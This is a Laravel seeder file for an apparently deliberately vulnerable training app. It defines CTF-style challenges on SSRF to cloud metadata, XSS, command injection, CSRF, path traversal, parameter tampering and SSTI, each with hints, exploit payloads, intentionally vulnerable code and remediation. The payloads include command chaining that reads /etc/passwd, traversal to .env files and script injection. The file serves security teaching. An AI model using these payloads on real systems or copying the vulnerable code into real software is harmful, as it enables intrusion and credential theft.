            'scenario' => '**IMPORTANT**: This challenge uses a COMPLETELY FAKE simulated metadata service. No real cloud credentials are involved. The fake service mimics the AWS EC2 Instance Metadata Service (IMDS). Use SSRF to reach `http://metadata.internal/` and extract the simulated IAM credentials. **These credentials are entirely fictional and cannot be used anywhere.** Retrieve the flag embedded in the fake credential response.',

            'learn_content' => "## SSRF → Cloud Metadata → Credential Theft

The most severe SSRF scenario is reaching a cloud provider's Instance Metadata Service (IMDS). In AWS, Azure, and GCP, every VM can reach a special link-local IP:
- AWS: `http://169.254.169.254/latest/meta-data/`
- Azure: `http://169.254.169.254/metadata/instance`
- GCP: `http://metadata.google.internal/`

These endpoints provide instance configuration — and crucially — **temporary IAM credentials** that can be used to make API calls to the cloud provider.

### The Attack Chain (Capital One 2019)
1. SSRF in a misconfigured WAF service
2. Attacker uses SSRF to reach `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
3. Returns the name of the attached IAM role
4. Fetches `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>`
5. Returns temporary `AccessKeyId`, `SecretAccessKey`, `Token`
6. Uses those credentials with AWS CLI to list/download S3 buckets
7. 100 million customer records exfiltrated

### This Lab's Setup
This challenge uses a **fake Docker container** (`metadata.internal`) that mimics the IMDS response format with completely fictional data. The \"credentials\" in the response cannot be used anywhere and are clearly labeled as fake.",

            'why_test_content' => "## Why Test SSRF to Metadata Services

This is the most critical SSRF scenario in cloud environments. Every major cloud provider has a metadata service. A single SSRF vulnerability in a cloud-hosted application can lead to complete cloud environment compromise.",

            'vapt_methodology' => "## Cloud SSRF Testing Methodology

1. Confirm SSRF exists (see basic SSRF challenge)
2. Try the standard metadata IPs: `http://169.254.169.254/`, `http://metadata.google.internal/`
3. Navigate the metadata tree: `/latest/meta-data/iam/security-credentials/`
4. Extract role name, then fetch credentials for that role
5. Assess what the role can do: `aws iam get-role-policy`, `aws sts get-caller-identity`",

            'evidence_guidance' => "## Metadata SSRF Evidence

1. SSRF request to the metadata endpoint
2. Response showing instance metadata
3. Request to the IAM credentials path
4. Response with AccessKeyId, SecretAccessKey, Token (redact/annotate in real reports)
5. Impact assessment: what permissions does this role have?",
        ]);

        $this->addHints($ch2, [
            1 => 'Use the same SSRF fetch endpoint. Try `http://metadata.internal/` — this is the fake metadata service.',
            2 => 'Navigate the metadata tree: try `http://metadata.internal/iam/security-credentials/fake-role`.',
            3 => 'The `/index.json` at the metadata service contains an `iam` object with `security-credentials`. The flag is embedded alongside the fake credentials. Retrieve it from `http://metadata.internal/`.',
        ]);

        $this->addExplanation($ch2,
            'SSRF allows reaching the simulated cloud metadata service, exposing fake IAM credentials — demonstrating the Capital One-style attack chain in a safe, isolated environment.',
            "In the real attack pattern, the SSRF request reaches the actual AWS IMDS at 169.254.169.254. The IMDS returns temporary IAM credentials with whatever permissions the EC2 instance role has. If that role has S3 read access, all buckets are immediately accessible. IMDSv2 (requiring a PUT pre-flight with a token) makes this harder but not impossible via SSRF.",
            "In real environments: complete cloud account compromise depending on IAM role permissions. Data exfiltration, resource creation (crypto mining), persistence mechanisms.",
            "Always test SSRF → metadata in cloud environments. Use IMDSv2, restrict instance roles to minimum required permissions, apply network egress controls."
        );

        $this->addRemediation($ch2,
            '// Same as basic SSRF – no URL validation allows metadata access',
            '// In addition to basic SSRF fixes:

// 1. Enable IMDSv2 on AWS (requires token, harder to exploit via SSRF)
// aws ec2 modify-instance-metadata-options --instance-id i-xxx \\
//   --http-tokens required --http-put-response-hop-limit 1

// 2. Block 169.254.169.254 at the security group / VPC level
// (Network ACL / Security Group outbound rules)

// 3. Restrict IAM role permissions to the absolute minimum needed
// Never attach AdministratorAccess or S3FullAccess to an instance role

// 4. Application-level IP check
if (str_starts_with($resolvedIp, \'169.254.\') ||
    str_starts_with($resolvedIp, \'100.100.\')) {  // Alibaba metadata
    abort(403);
}',
            "1. **Enable IMDSv2** on all cloud instances — significantly reduces SSRF exploitability\n2. **Least-privilege IAM roles** — instance roles should have only what the app needs\n3. **Network egress controls**: block 169.254.169.254 at VPC/security group level\n4. **Monitor metadata access**: AWS CloudTrail logs credential usage — alert on unexpected API calls\n5. **Regular SSRF testing**: include metadata access in every cloud application VAPT"
        );
    }

    // =========================================================================
    // A03 – Reflected XSS (easy)
    // =========================================================================
    private function seedReflectedXss(): void
    {
        $cat = ChallengeCategory::where('slug', 'injection')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a03-xss-reflected'], [
            'category_id'  => $cat->id,
            'title'        => 'Search Mirror — Reflected XSS',
            'difficulty'   => 'easy',
            'is_active'    => true,
            'sort_order'   => 15,
            'flag_dynamic' => true,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html',
            'cwe_url'      => 'https://cwe.mitre.org/data/definitions/79.html',
            'portswigger_url' => 'https://portswigger.net/web-security/cross-site-scripting/reflected',

            'learn_content' => '## Reflected XSS

**Reflected Cross-Site Scripting** occurs when user-supplied input is immediately echoed back in the HTTP response without proper encoding. Unlike stored XSS the malicious payload is not saved — it is reflected off the server in the same request.

### How It Works
1. Attacker crafts a URL containing a script payload in a query parameter
2. Victim clicks the link (via phishing, email, redirect)
3. Server reflects the unencoded input into the HTML response
4. Victim\'s browser executes the injected script in the context of the vulnerable site

### Impact
- Session cookie theft → account takeover
- Credential harvesting via phishing overlays
- Keylogging, form hijacking
- Redirect to malware delivery sites

### Prevalence
Reflected XSS is one of the most commonly found web vulnerabilities. It is particularly dangerous when combined with social engineering.',

            'why_test_content' => '## Why Test for Reflected XSS

Every security assessment of a web application must include XSS testing. Reflected XSS is in scope for:

- **Black-box pentests**: fuzz all input parameters reflected in responses
- **Code reviews**: look for any output rendered without `htmlspecialchars()` or equivalent
- **Bug bounties**: reflected XSS in sensitive contexts (login, payment) typically qualifies for medium-high payouts

The HelpDesk search feature is a classic target — users expect their search terms to appear in results, and developers often forget to encode the echo.',

            'scenario' => '## Scenario

The HelpDesk Knowledge Base includes a search feature at `/challenges/xss/search`. When a user searches for a term, the page displays: *"You searched for: [term]"*.

A junior developer added this feature quickly without consulting the security guidelines. Your job is to verify whether the search term is properly HTML-encoded before rendering.',

            'vapt_methodology' => '## Reflected XSS Testing Methodology

1. **Identify reflection points**: submit a unique string (e.g. `xsstest123`) and find where it appears in the response
2. **Test HTML context**: does `<b>test</b>` render as bold? If yes, HTML is unencoded
3. **Test script execution**: `<script>alert(1)</script>` — does an alert fire?
4. **Test attribute context**: `" onmouseover="alert(1)` — try breaking out of attribute values
5. **Confirm in source**: view-source to verify the payload is in the DOM unencoded
6. **Demonstrate impact**: use `document.cookie` or flag exfiltration payload
7. **Document**: capture request, response, and screenshot of alert firing',

            'evidence_guidance' => '## Evidence for Reflected XSS

1. Screenshot of the URL containing the XSS payload
2. Screenshot showing the JavaScript executing (alert box)
3. HTTP request/response pair from Burp Suite showing unencoded reflection
4. View-source screenshot showing `<script>` tag in HTML response
5. Optionally: PoC URL that a victim could click to trigger the XSS',
        ]);

        $this->addHints($ch, [
            1 => 'The search page at `/challenges/xss/search` reflects your query back on the page. Try submitting `<b>hello</b>` — does it render as bold text or as literal `&lt;b&gt;hello&lt;/b&gt;`?',
            2 => 'The query is reflected without encoding. Try `<script>alert(1)</script>` as your search term. Submit via the form or directly in the URL: `/challenges/xss/search?q=<script>alert(1)</script>`',
            3 => 'To get the flag: the page contains a hidden element `<span id="xss-flag">` with your flag in the `data-flag` attribute. Submit this payload: `<script>alert(document.getElementById(\'xss-flag\').dataset.flag)</script>` — the alert will show your flag.',
        ]);

        $this->addExplanation($ch,
            'The search query parameter `q` is passed directly to the Blade template and rendered with `{!! !!}` (unescaped output), allowing arbitrary HTML and JavaScript injection.',
            'Laravel\'s `{{ }}` syntax HTML-encodes output via `htmlspecialchars()`. The vulnerable code uses `{!! $query !!}` which bypasses this encoding entirely. Any HTML tags or JavaScript in `$query` are written raw into the DOM. When the browser parses the response, it executes the injected script with the full privileges of the origin — able to read cookies, make authenticated requests, and manipulate the DOM.',
            'Session hijacking, credential theft, malware distribution via phishing URLs, or defacement. Severity escalates when the reflected page is accessible to high-privilege users.',
            'Test all parameters that appear reflected in responses. Use automated scanners (Burp Active Scanner, OWASP ZAP), then confirm with manual payloads. Check both URL parameters and POST bodies.'
        );

        $this->addRemediation($ch,
            '{{-- Vulnerable: unescaped output --}}
<p>You searched for: {!! $query !!}</p>',
            '{{-- Secure: escaped output (Laravel default) --}}
<p>You searched for: {{ $query }}</p>

{{-- Or in PHP: --}}
echo htmlspecialchars($query, ENT_QUOTES, \'UTF-8\');',
            "1. **Always use `{{ }}` in Blade** — it calls `htmlspecialchars()` automatically\n2. **Never use `{!! !!}`** for user-controlled data — reserve it for trusted HTML from your own code\n3. **Content Security Policy (CSP)**: a strict CSP (`script-src \'self\'`) blocks inline scripts even if XSS exists\n4. **Input validation**: reject or strip HTML from fields that don't need it\n5. **Output context matters**: encode differently for HTML, JS, CSS, URL contexts"
        );
    }

    // =========================================================================
    // A03 – Command Injection (medium)
    // =========================================================================
    private function seedCommandInjection(): void
    {
        $cat = ChallengeCategory::where('slug', 'injection')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a03-cmd-injection'], [
            'category_id'  => $cat->id,
            'title'        => 'Ping of Doom — OS Command Injection',
            'difficulty'   => 'medium',
            'is_active'    => true,
            'sort_order'   => 16,
            'flag_dynamic' => true,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html',
            'cwe_url'      => 'https://cwe.mitre.org/data/definitions/78.html',
            'portswigger_url' => 'https://portswigger.net/web-security/os-command-injection',

            'learn_content' => '## OS Command Injection

**Command Injection** occurs when an application passes user-controlled data to a system shell without proper sanitisation. The attacker can terminate the intended command and append their own, achieving arbitrary OS command execution.

### Common Shell Separators
| Separator | Behaviour |
|-----------|-----------|
| `;`       | Run second command regardless |
| `&&`      | Run second command if first succeeds |
| `\|\|`    | Run second command if first fails |
| `` ` ` `` | Command substitution (backticks) |
| `$(cmd)`  | Command substitution |
| `\|`      | Pipe output to next command |
| `\n`      | Newline — works in some contexts |

### Real-World Examples
- Shellshock (CVE-2014-6271) — injected commands via HTTP headers into bash
- Citrix RCE vulnerabilities using command injection in web UIs
- Network device management interfaces exposing ping/traceroute tools',

            'why_test_content' => '## Why Test for Command Injection

Command injection is one of the most severe web vulnerabilities — successful exploitation gives the attacker OS-level access on the server. Any feature that passes user input to system tools (`ping`, `nslookup`, `whois`, `curl`, image conversion, PDF generation) must be tested.

**What you can do with command injection:**
- Read any file the web server can read (`/etc/passwd`, application source code, `.env`)
- Write files (drop a web shell for persistent access)
- Exfiltrate data, install malware
- Pivot to internal network resources',

            'scenario' => '## Scenario

The HelpDesk IT portal includes a **Network Diagnostics** page at `/challenges/cmd/ping`. IT staff use it to check if servers are reachable by entering a hostname or IP address — the server runs `ping -c 2 <host>` and displays the result.

A penetration tester suspects the host parameter is passed directly to the shell. Your goal: confirm OS command injection and retrieve your flag.',

            'vapt_methodology' => '## Command Injection Testing Methodology

1. **Identify the injection point**: find any feature that appears to run a system command
2. **Probe with time delay**: `; sleep 5` — a 5-second response delay confirms blind injection
3. **Confirm with benign command**: `; id` — if you see `uid=33(www-data)` the injection works
4. **Read sensitive files**: `; cat /etc/passwd`
5. **For flag**: `; id` or `; uname -a` will trigger flag reveal on this challenge
6. **Document**: capture the exact payload, full response, and server user context
7. **Escalation check**: can you write files? `; echo test > /var/www/public/test.txt` then browse to it',

            'evidence_guidance' => '## Evidence for Command Injection

1. HTTP request showing the injected payload in the host parameter
2. HTTP response containing OS command output (`uid=`, `/etc/passwd` contents, etc.)
3. Proof of server identity: output of `id`, `hostname`, `uname -a`
4. Burp Suite request/response pair
5. If blind injection: time-delay proof (Burp Intruder timing comparison)',
        ]);

        $this->addHints($ch, [
            1 => 'The ping tool at `/challenges/cmd/ping` takes a `host` parameter. Shell commands can be chained with `;`. Try adding `; id` after a hostname — e.g. submit `8.8.8.8; id` as the host.',
            2 => 'The command being run is `ping -c 2 <your-input>`. The `;` separator ends the ping command and starts a new one. Try: `127.0.0.1; id` — if you see `uid=33(www-data)` in the output, injection is confirmed.',
            3 => 'To get the flag: submit `127.0.0.1; id` as the host. Seeing the `uid=` output confirms OS command execution and will reveal your flag on the page automatically.',
        ]);

        $this->addExplanation($ch,
            'The host parameter is interpolated directly into a `shell_exec()` call without sanitisation, allowing shell metacharacters to chain additional OS commands.',
            'The vulnerable code runs: `shell_exec("ping -c 2 {$host} 2>&1")`. When `$host` is `127.0.0.1; id`, the shell interprets this as two commands: `ping -c 2 127.0.0.1` followed by `id`. The `;` is a shell command separator. PHP\'s `shell_exec()`, `exec()`, `system()`, and `passthru()` all pass their argument to `/bin/sh -c`, meaning any shell metacharacter works. The web server process runs as `www-data` — on misconfigured servers this account may have elevated privileges or access to sensitive files.',
            'Full OS command execution as the web server user. Attackers can read source code, credentials, pivot to internal systems, install reverse shells, and achieve persistent access. Rated Critical (CVSS 9.8+) in most contexts.',
            'Test all inputs that appear to invoke system processes. Use `; sleep 5` for blind detection. Automated tools: Commix (`commix --url http://target/ping?host=INJECT`), Burp Active Scanner.'
        );

        $this->addRemediation($ch,
            '// Vulnerable – direct interpolation into shell command
$output = shell_exec("ping -c 2 {$host} 2>&1");',
            '// Secure – use escapeshellarg() to treat input as a literal argument
$safeHost = escapeshellarg($host);
$output = shell_exec("ping -c 2 {$safeHost} 2>&1");

// Even better – avoid shell entirely, use a library or syscall
// For ping specifically, use a PHP socket library:
// $socket = socket_create(AF_INET, SOCK_RAW, getprotobyname(\'icmp\'));
// (Requires elevated privileges — often better to use a backend service)',
            "1. **Never pass user input to shell commands** — redesign the feature to avoid it entirely\n2. **`escapeshellarg()`** wraps input in single quotes and escapes internal single quotes — makes injection nearly impossible\n3. **Allowlist validation**: if only IP addresses are valid, validate with `filter_var(\$host, FILTER_VALIDATE_IP)` and reject anything else\n4. **Drop shell functions**: disable `shell_exec`, `exec`, `system`, `passthru` in `php.ini` `disable_functions` if not needed\n5. **Least privilege**: run the web server as a low-privilege user with no write access outside the web root"
        );
    }

    // =========================================================================
    // A01 – CSRF (easy)
    // =========================================================================
    private function seedCsrf(): void
    {
        $cat = ChallengeCategory::where('slug', 'broken-access-control')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a01-csrf'], [
            'category_id'  => $cat->id,
            'title'        => 'Silent Update — Cross-Site Request Forgery',
            'difficulty'   => 'easy',
            'is_active'    => true,
            'sort_order'   => 17,
            'flag_dynamic' => true,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html',
            'cwe_url'      => 'https://cwe.mitre.org/data/definitions/352.html',
            'portswigger_url' => 'https://portswigger.net/web-security/csrf',

            'learn_content' => '## What is CSRF?

**Cross-Site Request Forgery (CSRF)** tricks an authenticated user\'s browser into sending a forged HTTP request to a target site. Because the browser automatically includes cookies (including the session cookie), the server cannot distinguish the forged request from a legitimate one.

### How It Works
1. Victim is logged in to `bank.com`
2. Attacker lures victim to `evil.com`
3. `evil.com` contains a hidden form that auto-submits to `bank.com/transfer`
4. The victim\'s browser sends the request with their valid session cookie
5. The bank processes the request as if the user initiated it

### Real-World Impact
- Unauthorised fund transfers
- Account detail changes (email, password, phone)
- Admin actions performed without knowledge
- GDPR violation potential (unauthorised processing of user data)',

            'why_test_content' => '## Why Test for CSRF

CSRF is a classic web vulnerability that is easy to exploit when CSRF tokens are absent, but easy to prevent with a single token check. Testers must verify:

- All state-changing POST/PUT/DELETE endpoints have CSRF tokens
- Tokens are validated server-side (not just present in HTML)
- Tokens are user-specific and unpredictable
- SameSite cookie attributes are set correctly

In modern frameworks like Laravel, CSRF middleware is global — but developers sometimes disable it explicitly for convenience.',

            'scenario' => '## Scenario

The HelpDesk portal allows users to update their bio via a POST to `/challenges/csrf/update`. A junior developer disabled the CSRF middleware on this endpoint "temporarily" during debugging and never re-enabled it.

An attacker who knows the victim is logged in can host a page that silently updates the victim\'s bio. Your goal: demonstrate the CSRF by triggering the update without a valid CSRF token.',

            'vapt_methodology' => '## CSRF Testing Methodology

1. **Identify state-changing endpoints**: look for forms that update data (profile, password, settings)
2. **Inspect requests in Burp**: does every POST include a `_token` field?
3. **Remove the token**: intercept the request, delete the `_token` parameter, forward it — does the server accept it?
4. **Cross-origin test**: craft an HTML page that auto-submits the form from a different origin
5. **Check SameSite**: inspect the session cookie — is `SameSite=Lax` or `Strict` set?
6. **Document**: screenshot of successful state change without valid token',

            'evidence_guidance' => '## Evidence for CSRF

1. HTTP request showing POST body **without** `_token` field (or with invalid token)
2. HTTP response showing the update was accepted (HTTP 200, success message)
3. Proof that the bio was changed: before/after screenshots of the profile
4. PoC HTML page demonstrating cross-origin form submission',
        ]);

        $this->addHints($ch, [
            1 => 'The profile update form at `/challenges/csrf/form` normally sends a `_token` field. The `/challenges/csrf/update` endpoint has CSRF middleware disabled. Try submitting the form without the token using `curl` or by removing the token in Burp.',
            2 => 'Use curl to POST directly: `curl -b "laravel_session=YOUR_SESSION" -d "bio=hacked" http://localhost/challenges/csrf/update` — notice no `_token` is needed. The server accepts the request.',
            3 => 'The simplest proof: open `/challenges/csrf/form`, use Burp to intercept the POST, delete the `_token` field entirely from the request body, then forward. The server still processes the update and reveals the flag.',
        ]);

        $this->addExplanation($ch,
            'The `/challenges/csrf/update` endpoint has the VerifyCsrfToken middleware explicitly removed, allowing any origin to submit a form POST that the server will process with the victim\'s session.',
            'Laravel\'s CSRF protection works by embedding a per-session random token in every form (`@csrf`) and verifying it in the `VerifyCsrfToken` middleware. This endpoint uses `->withoutMiddleware(VerifyCsrfToken::class)`, bypassing that check entirely. Because the browser automatically attaches the session cookie to any request matching the domain, a form on any external page can trigger state changes on behalf of the logged-in user.',
            'Attacker can silently modify any data controlled by the vulnerable endpoint on behalf of any logged-in user who visits an attacker-controlled page. In more severe CSRF scenarios: password changes, fund transfers, admin privilege grants.',
            'Inspect all state-changing routes for CSRF token presence. Use Burp: intercept POST, delete `_token`, check if server returns 419 (CSRF failure) or 200 (vulnerable). Automated scanners: OWASP ZAP active scan, Burp Scanner.'
        );

        $this->addRemediation($ch,
            '// Vulnerable: CSRF middleware removed
Route::post(\'/csrf/update\', [CsrfController::class, \'update\'])
    ->withoutMiddleware(VerifyCsrfToken::class);',
            '// Secure: keep CSRF middleware (Laravel default)
Route::post(\'/csrf/update\', [CsrfController::class, \'update\']);

// In the Blade form, include:
// @csrf',
            "1. **Never disable VerifyCsrfToken** on state-changing endpoints\n2. **Include `@csrf`** in every form — Laravel handles the rest\n3. **Set SameSite=Strict** on session cookies for defence-in-depth\n4. **Use custom headers** for AJAX requests (`X-CSRF-Token`) — browsers block cross-origin custom headers\n5. **Double-submit cookie pattern** as fallback for stateless APIs"
        );

        // Create challenge-files directory with seeder files
        \Illuminate\Support\Facades\Storage::put('challenge-files/readme.txt', 'This is the CrappyWeb challenge files directory. Nothing secret here.');
    }

    // =========================================================================
    // A01 – Path Traversal (easy)
    // =========================================================================
    private function seedPathTraversal(): void
    {
        $cat = ChallengeCategory::where('slug', 'broken-access-control')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a01-path-traversal'], [
            'category_id'  => $cat->id,
            'title'        => 'File Fetch — Path Traversal',
            'difficulty'   => 'easy',
            'is_active'    => true,
            'sort_order'   => 18,
            'flag_dynamic' => true,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html',
            'cwe_url'      => 'https://cwe.mitre.org/data/definitions/22.html',
            'portswigger_url' => 'https://portswigger.net/web-security/file-path-traversal',

            'learn_content' => '## What is Path Traversal?

**Path Traversal** (also called Directory Traversal) allows an attacker to access files outside the intended directory by manipulating file path inputs with `../` sequences.

### How It Works
- Application accepts a filename like `readme.txt` and builds: `/var/www/storage/challenge-files/readme.txt`
- Attacker supplies: `../../.env`
- Server resolves: `/var/www/storage/challenge-files/../../.env` → `/var/www/.env`
- Application reads and returns the `.env` file

### Common Encodings to Bypass Filters
| Encoding | Value |
|----------|-------|
| Plain | `../` |
| URL-encoded | `%2e%2e%2f` |
| Double URL-encoded | `%252e%252e%252f` |
| Null byte | `../../../etc/passwd%00.jpg` |',

            'why_test_content' => '## Why Test for Path Traversal

Path traversal is consistently in the OWASP Top 10 (under A01 Broken Access Control). It is present any time an application:
- Serves files based on user-supplied names
- Generates reports or exports with user-controlled paths
- Loads templates or configurations from user input

Successful exploitation can expose `.env` files (database credentials, app keys), source code, private keys, and system files.',

            'scenario' => '## Scenario

The HelpDesk portal has a file download feature at `/challenges/path-traversal/download` that serves files from `storage/app/challenge-files/`. Staff can download readme files and release notes.

A security tester suspects the `file` parameter is appended to the path without validation. Your goal: escape the `challenge-files` directory and read a file outside it.',

            'vapt_methodology' => '## Path Traversal Testing Methodology

1. **Identify file serving endpoints**: look for `file=`, `path=`, `doc=`, `name=` parameters
2. **Test plain traversal**: submit `../readme.txt`, `../../.env`
3. **Test URL encoding**: `%2e%2e%2f.env`, `%2e%2e/.env`
4. **Test null bytes**: `../../../etc/passwd%00.txt` (PHP < 5.3.4 only)
5. **Test absolute paths**: `/etc/passwd`, `C:\Windows\win.ini`
6. **Confirm with `realpath()`**: check if the resolved path escapes the base directory
7. **Target high-value files**: `.env`, `database.php`, private keys, `/etc/passwd`',

            'evidence_guidance' => '## Evidence for Path Traversal

1. URL showing the traversal payload in the `file` parameter
2. HTTP response containing contents of a file outside the intended directory
3. Screenshot of the flag appearing on screen
4. Burp request/response pair showing the traversal',
        ]);

        $this->addHints($ch, [
            1 => 'The `/challenges/path-traversal/download?file=readme.txt` endpoint reads `storage/app/challenge-files/readme.txt`. The `file` parameter is appended directly. Try using `../` sequences to go up a directory level.',
            2 => 'The base directory is `storage/app/challenge-files/`. To read `storage/app/lfi_secret.txt` try `file=../lfi_secret.txt`. To reach the `.env` file, count the directories and use `../../.env` or deeper.',
            3 => 'Exact payload to trigger the flag: `?file=../../../.env` — this resolves outside the base dir and the flag appears. Or try `../lfi_secret.txt` to read a secret file left by the seeder.',
        ]);

        $this->addExplanation($ch,
            'The `file` parameter is concatenated with the base directory path without sanitisation, allowing `../` sequences to escape the intended directory.',
            'The vulnerable code builds the path as `$baseDir . \'/\' . $file` then calls `realpath()`. When `$file` is `../../.env`, PHP\'s `realpath()` resolves the `..` components and returns the absolute path to `.env` — which is outside `challenge-files/`. The application then reads and returns this file. A proper fix uses `realpath()` on the result and verifies it starts with the base directory path.',
            'Exposure of `.env` (contains `APP_KEY`, `DB_PASSWORD`), source code, private keys, or any file readable by the web server process. On Windows, UNC paths like `\\\\server\\share` may also be reachable.',
            'Fuzz the `file` parameter with `../` sequences and URL-encoded variants. Check if the response changes when traversal is added. Use `realpath()` comparison in code review to spot missing boundary checks.'
        );

        $this->addRemediation($ch,
            '// Vulnerable: no path validation
$path = storage_path(\'app/challenge-files/\') . $file;
return file_get_contents($path);',
            '// Secure: validate resolved path is inside base dir
$baseDir = realpath(storage_path(\'app/challenge-files\'));
$resolved = realpath($baseDir . DIRECTORY_SEPARATOR . $file);

if (!$resolved || strpos($resolved, $baseDir) !== 0) {
    abort(403, \'Access denied\');
}
return file_get_contents($resolved);',
            "1. **Always use `realpath()`** and verify the resolved path starts with the allowed base directory\n2. **Allowlist filenames**: if the set of valid files is known, validate against it explicitly\n3. **Strip traversal sequences**: `str_replace([\'../\', \'..\\\\\\\\\'], \'\', \$file)` — but `realpath()` check is more robust\n4. **Use Storage facade** with disk constraints: `Storage::disk(\'challenge-files\')->get(\$file)` — Laravel enforces disk root\n5. **Never expose raw filesystem paths** to users"
        );

        // Seed the challenge files
        \Illuminate\Support\Facades\Storage::put('challenge-files/readme.txt', 'HelpDesk Challenge Files - readme\n\nThis directory contains challenge artefacts. Nothing sensitive here.\n');
        \Illuminate\Support\Facades\Storage::put('challenge-files/notes.txt', 'Release notes for HelpDesk v2.1\n\n- Fixed ticket search pagination\n- Added dark mode support\n- Performance improvements\n');
        \Illuminate\Support\Facades\Storage::put('lfi_secret.txt', 'INTERNAL USE ONLY: lfi_secret_token=s3cr3t_lfi_p@55');
    }

    // =========================================================================
    // A01 – Password Parameter Tampering (medium)
    // =========================================================================
    private function seedPasswdTamper(): void
    {
        $cat = ChallengeCategory::where('slug', 'broken-access-control')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a01-passwd-tamper'], [
            'category_id'  => $cat->id,
            'title'        => 'Password Override — Parameter Tampering',
            'difficulty'   => 'medium',
            'is_active'    => true,
            'sort_order'   => 19,
            'flag_dynamic' => true,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html',
            'cwe_url'      => 'https://cwe.mitre.org/data/definitions/639.html',
            'portswigger_url' => 'https://portswigger.net/web-security/access-control',

            'learn_content' => '## What is Parameter Tampering?

**Parameter Tampering** occurs when an application trusts a user-supplied parameter that should be derived from server-side state. A classic example is a hidden form field like `target_user_id` — the UI shows your own ID, but an attacker can change it to any user\'s ID before submitting.

### Why This Happens
- Developers assume hidden fields are "invisible" and therefore safe
- Missing server-side verification of whether the authenticated user owns the target resource
- Confusing "obscurity" with "security"

### Related Vulnerabilities
- IDOR (Insecure Direct Object Reference)
- Mass Assignment
- Privilege Escalation via hidden `role` or `is_admin` fields',

            'why_test_content' => '## Why Test for Parameter Tampering

Any time you see a hidden form field or a request parameter that identifies a resource (user ID, ticket ID, order ID), you must test whether the server validates that:
1. The authenticated user owns the resource
2. The operation is authorised for that resource

Password change endpoints are especially sensitive — unauthorised password changes allow full account takeover.',

            'scenario' => '## Scenario

The HelpDesk portal has a "Change Password" feature at `/challenges/auth/change-password`. The form includes a hidden `target_user_id` field pre-filled with your own ID. The server uses this field to determine whose password to change.

Your goal: change another user\'s password by intercepting the form POST and modifying `target_user_id`.',

            'vapt_methodology' => '## Parameter Tampering Testing Methodology

1. **Open the change-password page** and view page source — find the hidden `target_user_id` field
2. **Intercept with Burp Suite**: intercept the POST when you submit the form
3. **Modify `target_user_id`**: change it from your ID to `1` (admin) or another user\'s ID
4. **Forward the request**: does the server return success?
5. **Verify**: try logging in as that user with the new password
6. **Document**: Burp screenshot showing the modified parameter and success response',

            'evidence_guidance' => '## Evidence for Parameter Tampering

1. Burp Suite screenshot showing the POST body with `target_user_id` changed to another user\'s ID
2. HTTP response confirming password was changed successfully
3. Screenshot of the flag appearing on the page
4. (Optional) Successful login as the target user with the new password',
        ]);

        $this->addHints($ch, [
            1 => 'The change-password form at `/challenges/auth/change-password` has a hidden input field: `<input type="hidden" name="target_user_id" value="YOUR_ID">`. Inspect the page source to find it. What happens if you change that value?',
            2 => 'Intercept the form POST in Burp Suite. The request body will contain `target_user_id=YOUR_ID&password=...`. Change `target_user_id` to `1` (admin) or another user\'s ID and forward the request.',
            3 => 'Exact steps: (1) go to `/challenges/auth/change-password`, (2) in Burp intercept the POST, (3) change `target_user_id=1`, (4) forward — server will change admin\'s password and the flag appears. The server does not verify the target user matches the logged-in user.',
        ]);

        $this->addExplanation($ch,
            'The password change endpoint trusts a client-supplied `target_user_id` parameter without verifying that it matches the authenticated user\'s session, allowing any user to reset any other user\'s password.',
            'The controller calls `$request->input(\'target_user_id\')` to determine which user\'s password to change, then calls `User::findOrFail($targetId)->update([\'password\' => Hash::make(...)])`. There is no check that `$targetId === auth()->id()`. A fix requires enforcing `$targetId = auth()->id()` from the session, never from request input.',
            'Full account takeover of any user including administrators. Attacker can reset the admin password, lock out legitimate users, and gain admin-level access to the application and potentially the underlying server.',
            'Inspect all state-changing endpoints for user-owned resources. Verify the controller uses `auth()->id()` from session rather than a user-supplied ID. Look for hidden fields named `user_id`, `target_id`, `owner_id` in forms.'
        );

        $this->addRemediation($ch,
            '// Vulnerable: trusts client-supplied target_user_id
$targetId = $request->input(\'target_user_id\');
$user = User::findOrFail($targetId);
$user->update([\'password\' => Hash::make($request->password)]);',
            '// Secure: always use the session user ID
$user = auth()->user();
$user->update([\'password\' => Hash::make($request->password)]);',
            "1. **Never trust client-supplied resource identifiers** for ownership operations — always derive from the authenticated session\n2. **Remove hidden `user_id` fields** from forms — the server always knows who is logged in via `auth()->id()`\n3. **Authorisation policy**: use Laravel Policies or Gates to enforce ownership: `\$this->authorize(\'update\', \$targetUser)`\n4. **Confirm current password**: require the user to supply their current password before changing it\n5. **Audit all hidden fields** in forms during code review"
        );
    }

    // =========================================================================
    // A03 – SSTI (medium)
    // =========================================================================
    private function seedSsti(): void
    {
        $cat = ChallengeCategory::where('slug', 'injection')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a03-ssti'], [
            'category_id'  => $cat->id,
            'title'        => 'Template Trap — Server-Side Template Injection',
            'difficulty'   => 'medium',
            'is_active'    => true,
            'sort_order'   => 20,
            'flag_dynamic' => true,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html',
            'cwe_url'      => 'https://cwe.mitre.org/data/definitions/94.html',
            'portswigger_url' => 'https://portswigger.net/web-security/server-side-template-injection',

            'learn_content' => '## What is Server-Side Template Injection?

**Server-Side Template Injection (SSTI)** occurs when user input is embedded into a template string that is then evaluated server-side. If the template engine (or a custom eval-based processor) treats user input as code rather than data, the attacker can inject template expressions that execute arbitrary code.

### Detection
- Inject a mathematical expression: `{{7*7}}` — if the output shows `49`, the input is being evaluated
- This confirms SSTI and the engine can be fingerprinted

### Impact Escalation
- **Data leak**: read environment variables, config values
- **File read**: `{{ file_get_contents(\'/etc/passwd\') }}`
